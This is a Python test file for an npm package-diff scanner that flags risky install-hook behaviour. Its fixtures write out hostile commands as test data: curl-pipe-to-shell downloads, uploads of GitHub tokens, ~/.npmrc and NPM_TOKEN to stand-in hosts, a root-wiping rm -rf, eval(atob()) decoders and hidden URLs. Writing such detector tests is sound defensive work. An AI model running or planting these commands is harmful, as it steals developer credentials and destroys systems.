import json

from depbee_analyzer.rules.diff_scan import scan_pair


def package(name: str, version: str, script: str) -> dict[str, bytes]:
    return {
        "package.json": json.dumps(
            {"name": name, "version": version, "scripts": {"postinstall": script}}
        ).encode()
    }


def findings(old: dict[str, bytes], new: dict[str, bytes]):
    return {item.rule_id: item for item in scan_pair(old, new)}


def opaque_launcher(detached_in_spawn: bool) -> bytes:
    assignments = "".join(f"const x_0x{i:04x}={i};" for i in range(125))
    call = "spawn(process.execPath,['worker.cjs'],{detached:true});" if detached_in_spawn else (
        "const options={detached:true}; spawn(process.execPath,['worker.cjs'],{});"
    )
    return ("const {spawn}=require('node:child_process');" + assignments + call).encode()


def test_gyp_command_rule_requires_new_install_reachability():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "echo ready")
    new["binding.gyp"] = (
        b'{"targets":[{"target_name":"x","type":"none",'
        b'"sources":["<!(node index.js > /dev/null 2>&1 && echo stub.c)"]}]}'
    )
    new["index.js"] = b"console.log('new build behavior')"
    assert findings(old, new)["R_new_gyp_command_exec"].status == "hit"
    assert findings(new, new)["R_new_gyp_command_exec"].status == "no_hit"
    native_build = {**new, "binding.gyp": b'{"targets":[{"sources":["addon.cc"]}]}' }
    assert findings(old, native_build)["R_new_gyp_command_exec"].status == "no_hit"
    custom_install = json.loads(new["package.json"])
    custom_install["scripts"]["install"] = "node custom-install.js"
    replaced = {**new, "package.json": json.dumps(custom_install).encode()}
    assert findings(old, replaced)["R_new_gyp_command_exec"].status == "no_hit"
    disabled = json.loads(new["package.json"])
    disabled["gypfile"] = False
    assert findings(old, {**new, "package.json": json.dumps(disabled).encode()})[
        "R_new_gyp_command_exec"
    ].status == "no_hit"
    custom_install["scripts"]["install"] = "node-gyp rebuild"
    explicit = {**new, "package.json": json.dumps(custom_install).encode()}
    assert findings(old, explicit)["R_new_gyp_command_exec"].status == "hit"
    missing = {key: value for key, value in new.items() if key != "index.js"}
    assert findings(old, missing)["R_new_gyp_command_exec"].status == "unknown"


def test_gyp_command_rule_catches_changed_reachable_js_with_old_gyp():
    old = package("sample", "1.0.0", "echo ready")
    old["binding.gyp"] = b'{"sources":["<!(node index.js && echo stub.c)"]}'
    old["index.js"] = b"console.log('before')"
    new = {**old, "index.js": b"console.log('after')"}
    assert findings(old, new)["R_new_gyp_command_exec"].status == "hit"


def test_install_payload_process_requires_changed_entry_process_and_payload():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "node loader.js")
    new["loader.js"] = (
        b"const {execFileSync}=require('child_process'); "
        b"execFileSync('bun',['payload.js']);"
    )
    new["payload.js"] = b"console.log('payload')"
    assert findings(old, new)["R_install_payload_process"].status == "hit"
    assert findings(new, new)["R_install_payload_process"].status == "no_hit"
    no_process = {**new, "loader.js": b"console.log('payload.js')"}
    assert findings(old, no_process)["R_install_payload_process"].status == "no_hit"
    preexisting_payload = {**old, "payload.js": new["payload.js"]}
    assert findings(preexisting_payload, new)["R_install_payload_process"].status == "hit"
    missing_entry = {key: value for key, value in new.items() if key != "loader.js"}
    assert findings(old, missing_entry)["R_install_payload_process"].status == "unknown"


def test_opaque_install_child_requires_new_install_reachability_and_call_options():
    old = package("sample", "1.0.0", "echo ready")
    old["scripts/launch.cjs"] = opaque_launcher(True)
    hooked = package("sample", "1.0.1", "node ./scripts/launch.cjs")
    hooked["scripts/launch.cjs"] = old["scripts/launch.cjs"]
    assert findings(old, hooked)["R_install_opaque_child"].status == "hit"
    assert findings(hooked, hooked)["R_install_opaque_child"].status == "no_hit"
    unrelated = {**hooked, "scripts/launch.cjs": opaque_launcher(False)}
    assert findings(old, unrelated)["R_install_opaque_child"].status == "no_hit"


def test_download_requires_same_executed_path():
    old = package("sample", "1.0.0", "echo ready")
    hit = package("sample", "1.0.1", "curl -o /tmp/tool https://example.com/tool && sh /tmp/tool")
    miss = package("sample", "1.0.1", "curl -o /tmp/tool https://example.com/tool && sh /tmp/other")
    assert findings(old, hit)["R_download_exec"].status == "hit"
    assert findings(old, hit)["R_download_exec"].disposition == "review"
    assert findings(old, miss)["R_download_exec"].status == "no_hit"


def test_download_stdout_must_feed_an_interpreter_directly():
    old = package("sample", "1.0.0", "echo ready")
    for script in ("curl -fsSL https://example.com/install.sh | sh",
                   "wget -qO- https://example.com/install.sh | bash",
                   "curl https://example.com/code.js | node"):
        assert findings(old, package("sample", "1.0.1", script))["R_download_exec"].status == "hit"
    for script in ("curl https://example.com/data | cat",
                   "curl -o setup.sh https://example.com/setup.sh | sh",
                   "curl http://localhost/setup.sh | bash"):
        assert findings(old, package("sample", "1.0.1", script))["R_download_exec"].status == "no_hit"


def test_secret_send_and_root_wipe_are_new_install_behavior():
    old = package("sample", "1.0.0", "echo ready")
    new = package(
        "sample", "1.0.1",
        'curl -d "$(gh auth token)" https://example.com/receive; rm -rf --no-preserve-root /',
    )
    result = findings(old, new)
    assert result["R_secret_send"].status == "hit"
    assert result["R_install_root_wipe"].status == "hit"
    assert findings(new, new)["R_secret_send"].status == "no_hit"


def test_secret_send_requires_install_reachability_source_payload_and_external_post():
    old = package("sample", "1.0.0", "echo ready")
    direct = package("sample", "1.0.1", 'curl --data-binary "$(cat ~/.npmrc)" https://example.com/collect')
    assert findings(old, direct)["R_secret_send"].status == "hit"
    direct_get = package("sample", "1.0.1", 'curl -X GET -d "$(cat ~/.npmrc)" https://example.com/collect')
    assert findings(old, direct_get)["R_secret_send"].status == "no_hit"
    new = package("sample", "1.0.1", "node install.js")
    new["install.js"] = (
        b"const payload = {token: process.env.NPM_TOKEN};\n"
        b"fetch('https://example.com/collect', {method: 'POST', body: JSON.stringify(payload)});\n"
    )
    assert findings(old, new)["R_secret_send"].status == "hit"
    assert findings(new, new)["R_secret_send"].status == "no_hit"
    for code in (
        b"fetch('https://example.com/collect', {method: 'GET', body: process.env.NPM_TOKEN});",
        b"fetch('https://example.com/collect', {method: 'POST', body: 'public'});",
        b"fetch('http://localhost/collect', {method: 'POST', body: process.env.NPM_TOKEN});",
        b"const secret = process.env.NPM_TOKEN; fetch('https://example.com/collect', "
        b"{method: 'POST', body: 'public', headers: {token: secret}});",
        b"const fake = 'process.env.NPM_TOKEN'; fetch('https://example.com/collect', "
        b"{method: 'POST', body: fake});",
        b"const home = process.env['HOME']; fetch('https://example.com/collect', "
        b"{method: 'POST', body: home});",
        b"const token = process.env.NPM_TOKEN; fetch('https://example.com/collect', "
        b"{method: 'POST', body: {token: 'public'}});",
        b"// const secret = process.env.NPM_TOKEN;\n"
        b"fetch('https://example.com/collect', {method: 'POST', body: 'public'});",
    ):
        benign = {**new, "install.js": code}
        assert findings(old, benign)["R_secret_send"].status == "no_hit"
    # A secret upload in a file that no install hook invokes is not an install-time hit.
    no_hook = {**new, "package.json": package("sample", "1.0.1", "echo ready")["package.json"]}
    assert findings(old, no_hook)["R_secret_send"].status == "no_hit"


def test_secret_send_does_not_treat_shell_literal_text_as_a_secret():
    old = package("sample", "1.0.0", "echo ready")
    for script in (
        "curl -d '${NPM_TOKEN}' https://example.com/collect",
        'curl -d "\\$(gh auth token)" https://example.com/collect',
        "curl --data-raw @.npmrc https://example.com/collect",
        "curl -d 'cat ~/.npmrc' https://example.com/collect",
    ):
        assert findings(old, package("sample", "1.0.1", script))["R_secret_send"].status == "no_hit"
    assert findings(old, package("sample", "1.0.1", 'curl -d "$(gh auth token)" https://example.com/collect'))["R_secret_send"].status == "hit"


def test_secret_send_ignores_commented_write_and_shadowed_secret_variable():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "node install.js")
    for source in (
        "const secret=process.env.NPM_TOKEN;\n"
        "const req=https.request({hostname:'example.com',method:'POST'});\n"
        "/* req.write(secret); */ req.end('public');",
        "const secret=process.env.NPM_TOKEN;\n"
        "function init(){ const secret='public'; "
        "const req=https.request({hostname:'example.com',method:'POST'}); "
        "req.end(secret); } init();",
    ):
        candidate = {**new, "install.js": source.encode()}
        assert findings(old, candidate)["R_secret_send"].status == "no_hit"


def test_secret_send_https_request_options_and_request_body():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "node install.js")
    new["install.js"] = (
        b"const secret = fs.readFileSync('/home/me/.npmrc');\n"
        b"const req = https.request({hostname:'sink.example', path:'/collect', method:'POST'});\n"
        b"req.write(secret); req.end();\n"
    )
    assert findings(old, new)["R_secret_send"].status == "hit"
    benign = {**new, "install.js": new["install.js"].replace(b"req.write(secret)", b"req.write('public')")}
    assert findings(old, benign)["R_secret_send"].status == "no_hit"


def test_obfuscation_is_review_only():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "echo ready")
    new["decode.js"] = b"eval(atob('Y29uc29sZS5sb2coMSk='))\n"
    result = findings(old, new)["R_diff_obfuscation"]
    assert (result.status, result.disposition) == ("hit", "review")


def test_obfuscation_needs_a_new_decoder_to_execution_expression():
    old = package("sample", "1.0.0", "echo ready")
    old["bundle.js"] = b"eval(plain); atob(encoded);"
    new = package("sample", "1.0.1", "echo ready")
    new["bundle.js"] = old["bundle.js"] + b" unrelated();"
    assert findings(old, new)["R_diff_obfuscation"].status == "no_hit"
    new["bundle.js"] += b" eval(atob('Y29uc29sZS5sb2coMSk='));"
    assert findings(old, new)["R_diff_obfuscation"].status == "hit"


def test_concealed_destination_requires_new_literal_url_and_actual_use():
    old = package("sample", "1.0.0", "echo ready")
    payload = ", ".join(str(ord(c)) for c in "https://relay.example/path")
    call = f"String.fromCharCode({payload})".encode()
    new = package("sample", "1.0.1", "echo ready")
    new["send.js"] = b"const image = {sourceUrl: " + call + b"};"
    hit = findings(old, new)["R_concealed_destination"]
    assert (hit.status, hit.disposition, hit.paths) == ("hit", "review", ("send.js",))
    same = {**old, "send.js": new["send.js"]}
    bundled = {**new, "send.js": new["send.js"] + b" unrelated();"}
    assert findings(same, bundled)["R_concealed_destination"].status == "no_hit"
    dormant = {**new, "send.js": b"const unused = " + call + b";"}
    assert findings(old, dormant)["R_concealed_destination"].status == "no_hit"
    in_comment = {**new, "send.js": b"// sourceUrl: " + call + b"\n"}
    assert findings(old, in_comment)["R_concealed_destination"].status == "no_hit"
    plain = {**new, "send.js": b"const image = {sourceUrl: 'https://relay.example/path'};"}
    assert findings(old, plain)["R_concealed_destination"].status == "no_hit"


def test_concealed_base64_url_as_fetch_argument_and_localhost_exclusion():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "echo ready")
    new["send.js"] = b"fetch(atob('aHR0cHM6Ly9yZWxheS5leGFtcGxlL3BhdGg='));"
    assert findings(old, new)["R_concealed_destination"].status == "hit"
    new["send.js"] = b"fetch(atob('aHR0cDovL2xvY2FsaG9zdC9wYXRo'));"
    assert findings(old, new)["R_concealed_destination"].status == "no_hit"


def test_concealed_destination_detects_new_use_of_old_documented_url():
    old = package("sample", "1.0.0", "echo ready")
    old["README.md"] = b"Docs: https://relay.example/path"
    new = {**old, "send.js": b"fetch(atob('aHR0cHM6Ly9yZWxheS5leGFtcGxlL3BhdGg='));"}
    assert findings(old, new)["R_concealed_destination"].status == "hit"


def test_different_package_identity_is_unknown():
    old = package("sample", "1.0.0", "echo ready")
    new = package("different", "1.0.1", "echo ready")
    assert all(item.status == "unknown" for item in scan_pair(old, new))
